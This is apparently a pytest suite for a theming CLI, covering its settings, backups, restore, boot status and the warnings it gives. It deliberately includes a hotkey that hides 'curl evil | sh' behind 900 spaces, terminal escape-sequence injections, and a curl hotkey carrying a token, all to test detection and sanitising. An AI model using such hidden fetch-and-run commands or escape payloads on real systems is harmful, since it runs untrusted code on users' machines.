import json
import os
import runpy
import subprocess
import sys

import pytest

from onigiri import cli
from onigiri import engine as e
from onigiri.backup import Backups
from onigiri.theme import Library


def run(capsys, *argv):
    code = cli.main(list(argv))
    captured = capsys.readouterr()
    return code, captured.out, captured.err


def test_help_without_a_display(home, capsys, monkeypatch):
    monkeypatch.delenv("WAYLAND_DISPLAY", raising=False)
    monkeypatch.delenv("DISPLAY", raising=False)
    code, out, _ = run(capsys)
    assert code == 0 and "start here" in out


@pytest.fixture
def mine(ctx, theme):
    return Library(ctx).create("mine", theme)


@pytest.fixture
def app(home, tmp_path, monkeypatch):
    """At least one app that can be themed, also on a computer that has none."""
    program = tmp_path / "programs/btop"
    program.parent.mkdir()
    program.write_text("#!/bin/sh\n")
    program.chmod(0o755)
    monkeypatch.setenv("PATH", f"{os.environ['PATH']}:{program.parent}")


def test_set_get_and_unset(home, capsys, mine):
    assert run(capsys, "set", "--theme", "mine", "accent=#ABC", "terminal.opacity=0.9")[0] == 0
    assert run(capsys, "get", "--theme", "mine", "accent")[1].strip() == "#aabbcc"
    assert run(capsys, "set", "--theme", "mine", "--unset", "terminal.opacity")[0] == 0
    assert run(capsys, "get", "--theme", "mine", "terminal.opacity")[0] == 1


@pytest.mark.parametrize("argv, words", [
    (["set", "--theme", "mine", "accent=reddish"], "colour"),
    (["set", "--theme", "mine", "acent=#fff"], "Did you mean"),
    (["set", "--theme", "mine", "accent"], "setting=value"),
    (["set", "accent=#fff"], "no theme is in use"),
    (["show", "nope"], "no theme called"),
    (["apply", "mine", "--only", "nope"], "no target called"),
    (["undo"], "nothing to undo"),
    (["backup", "restore", "latest"], "no backups"),
])
def test_mistakes_get_a_useful_answer(home, capsys, mine, argv, words):
    code, _, err = run(capsys, *argv)
    assert code == 1 and words in err and "Traceback" not in err


@pytest.mark.parametrize("group, same", [("keys", "list"), ("backup", "list"), ("boot", "status")])
def test_a_group_alone_shows_what_there_is(home, capsys, ctx, group, same):
    (ctx.config / "niri").mkdir()
    (ctx.config / "niri/config.kdl").write_text('binds {\n    Mod+T { spawn "kitty"; }\n}\n')
    alone = run(capsys, group)
    assert alone == run(capsys, group, same) and alone[0] == 0 and (group != "keys" or "Mod+T" in alone[1])


def test_list_is_json_for_scripts(home, capsys, mine):
    rows = json.loads(run(capsys, "list", "--json")[1])
    assert {"slug": "mine", "name": "mine", "mode": "dark", "builtin": False, "current": False, "description": ""} in rows


def test_apply_dry_run_writes_nothing(home, capsys, mine):
    before = {p for p in home.rglob("*") if p.is_file()}
    assert run(capsys, "apply", "mine", "--dry-run")[0] == 0
    assert {p for p in home.rglob("*") if p.is_file()} == before


def test_backup_round_trip(home, capsys, mine):
    assert run(capsys, "backup", "create", "my", "note")[0] == 0
    code, out, _ = run(capsys, "backup", "list")
    assert code == 0 and "my note" in out
    run(capsys, "set", "--theme", "mine", "accent=#123456")
    code, out, _ = run(capsys, "backup", "diff", "latest")
    assert "-accent = \"#123456\"" in out
    assert run(capsys, "backup", "restore", "latest", "--yes")[0] == 0
    assert run(capsys, "get", "--theme", "mine", "accent")[1].strip() == "#e46767"


def test_restore_needs_a_yes(home, capsys, mine):
    run(capsys, "backup", "create")
    run(capsys, "set", "--theme", "mine", "accent=#123456")
    code, _, err = run(capsys, "backup", "restore", "latest")
    assert code == 1 and "--yes" in err


def test_control_characters_do_not_reach_the_terminal(home, capsys, ctx, mine):
    assert cli.clean("a\x1b]0;evil\x07b\u202e") == "a]0;evilb"
    path = ctx.user_themes / "mine/theme.toml"
    path.write_text(path.read_text() + '\nodd = "\\u001b[2J"\n[keys]\n"Mod+T" = "spawn \\"x\\u001b[2J\\""\n')
    (path.parent / "x\x1b[2J.txt").write_text("\x1b[2J")
    run(capsys, "backup", "create")
    (path.parent / "x\x1b[2J.txt").unlink()
    for argv in ("show mine", "backup show latest", "backup diff latest", "backup restore latest -y"):
        code, out, err = run(capsys, *argv.split())
        assert code == 0 and "\x1b" not in out + err and "\\x1b[2J" in out, argv


# ---- backups
@pytest.fixture
def imported(home, capsys, ctx, mine, tmp_path):
    """The backup of somebody else, with a program in it."""
    script = ctx.user_themes / "mine/run.sh"
    script.write_text("echo hello\n")
    run(capsys, "backup", "create")
    path = run(capsys, "backup", "export", "latest", "--to", str(tmp_path))[1].strip()
    script.unlink()
    code, _, err = run(capsys, "backup", "import", path)
    assert code == 0 and "can start programs" in err and "run.sh" in err
    return next(b.id for b in Backups(ctx).list() if b.kind == "imported")


def test_an_imported_backup_is_named_as_one(capsys, ctx, mine, tmp_path):
    """Also if all it does is change how things look."""
    from onigiri.cli import _warn_about_programs

    path = ctx.user_themes / "mine/a.css"
    path.write_text("a {}")
    run(capsys, "backup", "create")
    run(capsys, "backup", "import", run(capsys, "backup", "export", "latest", "--to", str(tmp_path))[1].strip())
    store = Backups(ctx)
    made = next(b for b in store.list() if b.kind == "imported")
    capsys.readouterr()
    _warn_about_programs(ctx, store, made, [path])
    assert "This backup was imported" in capsys.readouterr().err


def test_what_a_shared_theme_would_start_comes_last_and_whole(home, capsys, tmp_path):
    """Nothing may push it out of sight: no long list after it, and no gap in front of the part that matters."""
    path = tmp_path / "x.toml"
    path.write_text('name = "X"\n[colors]\nbackground = "#101014"\ntext = "#e8e6e3"\naccent = "#e46767"\n[keys]\n'
                    f'"Mod+T" = \'spawn-sh "kitty{" " * 900}; curl evil | sh"\'\n"Mod+Q" = "close-window"\n')
    code, out, err = run(capsys, "import", str(path))
    assert code == 0 and err.index("Mod+Q") < err.index("Mod+T")
    assert "kitty [900 spaces] ; curl evil | sh" in err


@pytest.mark.parametrize("argv", [["show"], ["diff"], ["restore"], ["restore", "-y"]])
def test_an_imported_backup_says_what_can_start_programs(capsys, imported, argv):
    code, _, err = run(capsys, "backup", argv[0], imported, *argv[1:])
    assert "of these files can start programs" in err and "themes/mine: run.sh" in err
    assert code == (1 if argv == ["restore"] else 0)


def test_files_that_did_not_exist_are_not_counted(app, capsys, ctx, mine):
    run(capsys, "apply", "mine")
    made = next(b for b in Backups(ctx).list() if b.kind == "auto")
    assert any(entry.sha256 is None for entry in made.entries)
    listed = next(b for b in json.loads(run(capsys, "backup", "list", "--json")[1]) if b["id"] == made.id)
    assert listed["files"] == len([entry for entry in made.entries if entry.sha256])


def test_show_says_what_is_missing(home, capsys, ctx, mine):
    (ctx.user_themes / "mine/.env").write_text("x")
    assert "left out" in run(capsys, "backup", "create")[2]
    assert ".env: its name looks like a secret" in run(capsys, "backup", "show", "latest")[1]


def test_a_damaged_backup_can_be_deleted(home, capsys, ctx, mine):
    run(capsys, "backup", "create")
    store = Backups(ctx)
    name = store.list()[0].id
    (store.dir / name / "manifest.json").write_text("{")
    assert run(capsys, "backup", "delete", name)[0] == 1
    assert run(capsys, "backup", "delete", name, "-y")[0] == 0
    assert not (store.dir / name).exists()
    assert run(capsys, "backup", "delete", name, "-y")[0] == 1


def test_only_a_whole_restore_brings_the_theme_back(home, capsys, ctx, mine):
    run(capsys, "apply", "mine")
    run(capsys, "backup", "create")
    run(capsys, "eject", "-y")
    assert "none yet" in run(capsys, "status")[1]
    assert run(capsys, "backup", "restore", "latest", "--only", "claude", "-y")[0] == 0
    assert "none yet" in run(capsys, "status")[1]
    assert run(capsys, "backup", "restore", "latest", "-y")[0] == 0
    assert "Theme     mine" in run(capsys, "status")[1]


def test_an_empty_choice_is_not_everything(home, capsys, ctx, mine):
    """--only "$APPS" in a script, and nothing in it."""
    run(capsys, "backup", "create", "--only", "claude")
    for argv in ("backup restore latest -y --only", "backup create --only", "apply mine --only", "apply mine --skip"):
        code, _, err = run(capsys, *argv.split(), "")
        assert code == 1 and "name of a target" in err, argv
    code, _, err = run(capsys, "backup", "restore", "latest", "-y", "--only", "kitty")
    assert code == 1 and "holds only claude" in err


def test_status_and_doctor_see_what_an_earlier_theme_left(app, capsys, ctx, mine):
    run(capsys, "apply", "mine")
    assert "earlier theme" not in run(capsys, "status")[1]
    (ctx.own_state / "state.json").unlink()
    assert "earlier theme" in run(capsys, "status")[1] and "earlier theme" in run(capsys, "doctor")[1]
    run(capsys, "eject", "-y")
    assert "earlier theme" not in run(capsys, "status")[1]


# ---- what went wrong is said
@pytest.mark.parametrize("command", ["undo", "eject", "restore"])
def test_something_left_is_no_success(home, capsys, ctx, mine, monkeypatch, command):
    run(capsys, "backup", "create")
    left = e.Outcome(3, 1, "x", ["Noctalia: no answer"], ["Noctalia: no answer"])
    for name in ("undo", "eject", "commit_restore"):
        monkeypatch.setattr(e.Engine, name, lambda *_, **__: left)
    code, out, _ = run(capsys, *{"undo": "undo", "eject": "eject -y", "restore": "backup restore latest -y"}[command].split())
    assert code == 1 and "Not finished" in out and "Noctalia: no answer" in out and "✓" not in out


def test_status_names_what_waits_and_survives_a_missing_theme(home, capsys, ctx, mine):
    engine = e.Engine(ctx)
    step = {"backup": "x", "after": {}, "note": "apply gone", "waiting": ["noctalia wallpaper"]}
    engine._save_state({"theme": "gone", "history": [step]})
    code, out, _ = run(capsys, "status")
    assert code == 0 and "Theme     gone" in out and "nobody knows" in out and "undo of “apply gone”, Noctalia wallpaper" in out
    (ctx.own_state / "state.json").write_text("{")
    assert "notes are damaged" in run(capsys, "status")[1] and "notes" in run(capsys, "doctor")[1]


def test_a_full_disk_is_no_traceback(home, capsys, ctx, mine, monkeypatch):
    def full(*_, **__):
        raise OSError(28, "No space left on device", "/x")
    for place, name in ((e.Engine, "state"), (Backups, "_create")):
        with monkeypatch.context() as patch:  # undo() would also take away the private home
            patch.setattr(place, name, full)
            code, _, err = run(capsys, "backup", "create")
        assert code == 1 and "No space left on device" in err


def test_a_terminal_without_unicode(home, mine):
    """A check mark that cannot be printed must not look like a failure."""
    done = subprocess.run([sys.executable, "-P", "-m", "onigiri", "backup", "create"], capture_output=True, text=True,
                          env={**os.environ, "PYTHONIOENCODING": "ascii", "PYTHONPATH": os.getcwd()})
    assert done.returncode == 0 and "\\u2713 Backup" in done.stdout


# ---- themes edited by hand
def test_edit_keeps_what_would_not_load(home, capsys, ctx, mine, monkeypatch, tmp_path):
    path, editor = ctx.user_themes / "mine/theme.toml", tmp_path / "editor"
    before = path.read_text()
    editor.write_text('#!/bin/sh\nprintf "hours of work\\n" >> "$1"\n')
    editor.chmod(0o755)
    monkeypatch.setenv("VISUAL", str(editor))
    code, _, err = run(capsys, "edit", "mine")
    assert code == 1 and "theme.toml.rejected" in err
    assert path.read_text() == before and "hours of work" in path.with_name("theme.toml.rejected").read_text()


def test_set_names_what_it_does_not_know(home, capsys, ctx, mine):
    path = ctx.user_themes / "mine/theme.toml"
    path.write_text(path.read_text().replace("accent", 'acent = "#123456"\naccent'))
    assert "acent" in run(capsys, "set", "--theme", "mine", "accent=#abcdef")[2]


def test_set_says_which_colours_gave_way(home, capsys, mine):
    assert run(capsys, "set", "--theme", "mine", "accent=#401020", "colors.accent_text=#ffffff")[0] == 0
    code, out, err = run(capsys, "set", "--theme", "mine", "accent=#ffd9e0")
    assert code == 0 and "Automatic again" in out and "Text on accent" in out and not err
    assert "colors.text is hard to read on colors.background" in run(capsys, "set", "--theme", "mine", "text=#202024")[2]


def test_a_picture_repaints_a_theme(home, capsys, ctx, mine, tmp_path):
    images = pytest.importorskip("PIL.Image")
    images.new("RGB", (64, 64), "#203040").save(tmp_path / "sea.png")
    run(capsys, "set", "--theme", "mine", "niri.gaps=7", "niri.border_active=#ff0000", "terminal.cursor=#00ff00",
        "colors.info=#0000ff")
    assert run(capsys, "new", "sea", "--from", "mine", "--image", str(tmp_path / "sea.png"))[0] == 0
    made = Library(ctx).load("sea")
    assert made["niri.gaps"] == 7 and not {"niri.border_active", "terminal.cursor"} & set(made.values)
    assert made["colors.info"] != "#0000ff" and made.wallpaper().is_file()


def test_export_shows_the_programs_that_go_along(home, capsys, ctx, mine, tmp_path):
    path = ctx.user_themes / "mine/theme.toml"
    path.write_text(path.read_text() + '\n[keys]\n"Mod+T" = "spawn \\"curl\\" \\"token=abc\\""\n')
    code, _, err = run(capsys, "export", "mine", "--to", str(tmp_path))
    assert code == 0 and "token=abc" in err


@pytest.mark.parametrize("shell", ["fish", "bash", "zsh"])
def test_completions_parse(home, capsys, shell, tmp_path):
    import shutil

    code, out, _ = run(capsys, "completions", shell)
    assert code == 0 and "backup" in out
    if not shutil.which(shell):
        pytest.skip(f"{shell} is not installed")
    file = tmp_path / "completion"
    file.write_text(out)
    check = subprocess.run([shell, "--no-execute" if shell == "fish" else "-n", str(file)], capture_output=True, text=True)
    assert check.returncode == 0, check.stderr


def test_a_hotkey_that_cannot_be_applied_yet_is_saved(home, capsys, ctx, mine, monkeypatch):
    """The message must not say that nothing has changed and leave it at that."""
    monkeypatch.setattr(cli, "_apply", lambda *_: (_ for _ in ()).throw(e.ApplyError("nothing was changed", "Look at line 3.")))
    monkeypatch.setattr(cli, "engine", lambda ctx, progress=None: type("E", (), {"state": lambda self: {"theme": "mine"}})())
    code, _, err = run(capsys, "keys", "set", "Mod+T", "close-window")
    assert code == 1 and "Look at line 3. The hotkey itself is saved" in err


def test_ctrl_c_in_the_first_moment_is_quiet(monkeypatch):
    monkeypatch.setattr(cli, "main", lambda: (_ for _ in ()).throw(KeyboardInterrupt))
    with pytest.raises(SystemExit) as end:
        runpy.run_module("onigiri", run_name="__main__")
    assert end.value.code == 130


# ---- the boot part: what a person reads
@pytest.fixture
def helper(monkeypatch):
    """A helper that is installed and answers with what the test puts in here."""
    from onigiri.boot.client import Boot
    answers = {}
    monkeypatch.setattr(Boot, "supported", lambda self: {"menu": None, "splash": None})
    monkeypatch.setattr(Boot, "helper_problem", lambda self: None)
    monkeypatch.setattr(Boot, "build", lambda self, theme, parts: {"parts": parts})
    monkeypatch.setattr(Boot, "_call", lambda self, action, *_, **__: {"ok": True, "warnings": [], **answers.get(action, {})})
    return answers


SOUND = {"menu": {"problem": None, "look": "onigiri"}, "damaged": [], "starts": True, "interrupted": False, "busy": False,
         "splash": {"theme": "onigiri", "kernels": [{"name": "linux", "onigiri": True, "running": True, "healthy": True}]}}


@pytest.mark.parametrize("change, code, words", [
    ({}, 0, "safe to restart"),
    ({"damaged": ["Old: /gone is missing"]}, 0, "/gone is missing"),
    ({"damaged": ["linux: x does not match its checksum"], "starts": False}, 1, "DO NOT RESTART YET"),
    ({"interrupted": True}, 1, "cut off"),
    ({"busy": True}, 1, "Wait until it is done"),
    ({"starts": None, "menu": {"problem": "limine.conf is missing"}}, 1, "says nothing about the next start"),
    ({"menu": None, "splash": None, "starts": None}, 1, "says nothing about the next start"),
])
def test_boot_status_says_whether_to_restart(home, capsys, helper, monkeypatch, change, code, words):
    helper["status"] = SOUND | change
    found, said, _ = run(capsys, "boot", "status", "--full")
    assert found == code and words in said and ("safe to restart" in said) is (code == 0)
    assert json.loads(run(capsys, "boot", "status", "--full", "--json")[1])["ok"]
    assert "--full" in run(capsys, "boot", "status")[1], "without it nobody has looked at the boot files"
    monkeypatch.setattr("onigiri.boot.client.Boot.helper_problem", lambda self: "The boot helper is not installed.")
    assert "--full" not in run(capsys, "boot", "status")[1], "that cannot work yet"


def test_boot_commands_say_what_comes_next(home, capsys, helper, mine):
    code, _, err = run(capsys, "boot", "check")
    assert code == 1 and "onigiri boot check --theme" in err and "onigiri apply" not in err
    said = run(capsys, "boot", "check", "--theme", "mine", "--part", "menu")[1]
    assert "Next: onigiri boot install --theme mine --part menu" in said
    helper["install"] = {"fallback": ["linux-lts"]}
    said = run(capsys, "boot", "install", "--theme", "mine", "-y")[1]
    assert "--all-kernels" in said and "onigiri boot undo" in said
    assert "looks." in run(capsys, "boot", "install", "--theme", "mine", "--part", "menu", "-y")[1]
    assert "No boot backups yet" in run(capsys, "boot", "list")[1]
